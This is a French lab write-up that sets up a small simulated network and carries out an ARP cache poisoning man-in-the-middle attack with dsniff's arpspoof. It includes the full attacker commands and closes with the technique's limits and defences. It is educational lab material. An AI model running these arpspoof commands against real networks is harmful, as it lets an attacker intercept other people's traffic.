# Adressage réseau

* Réseau : 10.1.0.0/24

* PC1 : 10.1.0.1/24

* RED1 (attaquant) : 10.1.0.100/24

* R1 interface vers LAN : 10.1.0.254/24

* Tous ont pour passerelle par défaut : 10.1.0.254


<img width="702" height="353" alt="image" src="https://github.com/user-attachments/assets/6256df86-04b0-4799-9f4f-15c9b30b5327" />

# Configuration de base

## Routeur R1
````
conf t
 hostname R1

 interface e0/0        ! vers SW1
  ip address 10.1.0.254 255.255.255.0
  no shutdown

 interface e0/1        ! vers ext-conn-0 (Internet)
  ip address dhcp      ! si ton ext-conn fait du DHCP/NAT
  no shutdown

 ! route par défaut vers Internet
 ip route 0.0.0.0 0.0.0.0 e0/1
end
wr
````

Si le DHCP ne fonctionne pas sur e0/1, ce n’est pas grave pour l’attaque, tu peux même laisser cette interface non configurée, l’ARP poisoning fonctionnera tant que les machines ont une passerelle (10.1.0.254) à joindre.

## Switch SW1

````
conf t
 hostname SW1
 interface e0/0
  no shutdown
 interface e0/1
  no shutdown
 interface e0/2
  no shutdown
end
wr
````

Aucune config de VLAN particulière n’est nécessaire, tout peut rester en VLAN 1.

## PC1 et RED1

Dans CML, les PC sont des Linux avec l’interface ens3.

Sur PC1

````
# On nettoie l’interface
sudo ip addr flush dev ens3

# Adresse IP
sudo ip addr add 10.1.0.1/24 dev ens3
sudo ip link set ens3 up

# Passerelle par défaut
sudo ip route add default via 10.1.0.254
````

Sur RED1

````
sudo ip addr flush dev ens3
sudo ip addr add 10.1.0.100/24 dev ens3
sudo ip link set ens3 up
sudo ip route add default via 10.1.0.254
````

# Vérifier la connectivité

Sur PC1

````
ping 10.1.0.254      # vers R1
ping 10.1.0.100      # vers RED1
````
<img width="676" height="359" alt="image" src="https://github.com/user-attachments/assets/51f2a57e-d7df-4130-9549-802705988288" />


Sur RED1

````
ping 10.1.0.1        # vers PC1
ping 10.1.0.254      # vers R1
````
<img width="670" height="303" alt="image" src="https://github.com/user-attachments/assets/2947d6fe-1218-48d5-8a64-5e0c97499fb8" />

# Afficher les tables ARP

Sur PC1 et RED1, taper la commande ``ip neigh show`` ou ``arp -n``

PC1

<img width="856" height="77" alt="image" src="https://github.com/user-attachments/assets/8b02873f-64fa-4e3c-8ad1-cc557dc501a1" />

RED1

<img width="858" height="77" alt="image" src="https://github.com/user-attachments/assets/8501521f-f602-415c-b5f7-9dbb3439c55b" />


Sur R1, taper la commande ``sh ip arp``

<img width="744" height="166" alt="image" src="https://github.com/user-attachments/assets/7558fe01-7b3c-4cca-ae01-dc6226005a83" />

# Dans un fonctionnement standard, quel trafic est interceptable ?

Dans un réseau commuté normal, un hôte ne voit que :
* le trafic qui lui est directement adressé (unicast vers sa MAC) ;
* le trafic broadcast (ARP, DHCP…) ;
* éventuellement du multicast.

Il ne peut pas voir les trames unicast échangées entre deux autres machines du même VLAN, car le switch envoie ces trames uniquement sur le port où se trouve le destinataire.

C’est précisément ce que l’attaque ARP cache poisoning permet de contourner.

# Activer l’IPv4 forwarding sur PC1

Pour une attaque de type Man in the Middle avec RED1 comme attaquant, il faut que RED1 se comporte comme un petit routeur, afin de relayer le trafic entre PC1 et R1 après l’avoir intercepté.

Sur RED1
````
# Activer le routage IPv4
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
````

<img width="684" height="38" alt="image" src="https://github.com/user-attachments/assets/daa9f5a8-bd7d-4b1a-ac0f-494eeb080de2" />

# Lancer l'attaque arpspoof

Sur RED1, installer l'outil ``dsniff``

````
sudo apt update
sudo apt install dsniff
````

Depuis RED1, je vais empoisonner les caches ARP de PC1 et de R1 pour que tous deux associent l’adresse IP de leur correspondant à la MAC de RED1.

Dans un premier terminal sur RED1:
````
sudo arpspoof -i ens3 -t 10.1.0.1   10.1.0.254
````
RED1 dit à PC1 : "10.1.0.254 (la passerelle) a mon adresse MAC."

Dans un second terminal sur RED1:
````
sudo arpspoof -i ens3 -t 10.1.0.254 10.1.0.1
````
RED1 dit à R1 : "10.1.0.1 (PC1) a mon adresse MAC."

Après quelques secondes, je vérifie à nouveau les tables ARP :
<img width="857" height="77" alt="image" src="https://github.com/user-attachments/assets/a2f0a6ee-457c-4861-8c66-ad2825556cde" />
<img width="737" height="168" alt="image" src="https://github.com/user-attachments/assets/5659dc9c-dd3d-43d5-b2b5-231df7e74a89" />

Sur PC1 :
``arp -n`` montre l’entrée pour 10.1.0.254 avec la MAC de RED1.

Sur R1 : 
``sh ip arp`` montre là aussi la MAC de RED1.

Le trafic de PC1 vers Internet passe maintenant par RED1, qui le relaye ensuite vers R1 grâce à l’IP forwarding.

# Quelles sont les limites de cette technique ?

* Elle ne fonctionne que dans le même segment de diffusion (même VLAN / même réseau L2), car ARP est un protocole local.

* Les entrées ARP ont une durée de vie limitée : il faut maintenir l’empoisonnement en envoyant régulièrement des paquets ARP falsifiés.

* Certains équipements réseau implémentent des mécanismes de sécurité (Dynamic ARP Inspection, DHCP snooping, IP/MAC binding) qui peuvent bloquer ou détecter ce type d’attaque.

* Même si j'interceptes le trafic, les protocoles chiffrés (HTTPS, SSH, TLS en général) empêchent de lire le contenu utile (on voit les flux mais pas les données en clair).

# Type d'attaque

Il s’agit d’une attaque de type Man in the Middle (MITM) réalisée par empoisonnement du cache ARP (ARP cache poisoning / ARP spoofing).

# Comment se protéger ?

* Sur les switchs gérés : activer Dynamic ARP Inspection (DAI), DHCP Snooping, des mécanismes d’IP source guard / IP-MAC binding.

* Fixer des entrées ARP statiques pour les équipements critiques (routeurs, serveurs), quand c’est réaliste.

* Segmenter le réseau en VLAN pour limiter la portée d’un attaquant.

* Utiliser des protocoles chiffrés (HTTPS, SSH, TLS, VPN) afin que, même si un attaquant intercepte le trafic, il ne puisse pas exploiter facilement son contenu.

* Sur les postes, utiliser des outils de détection d’ARP spoofing qui surveillent les changements suspects dans la table ARP.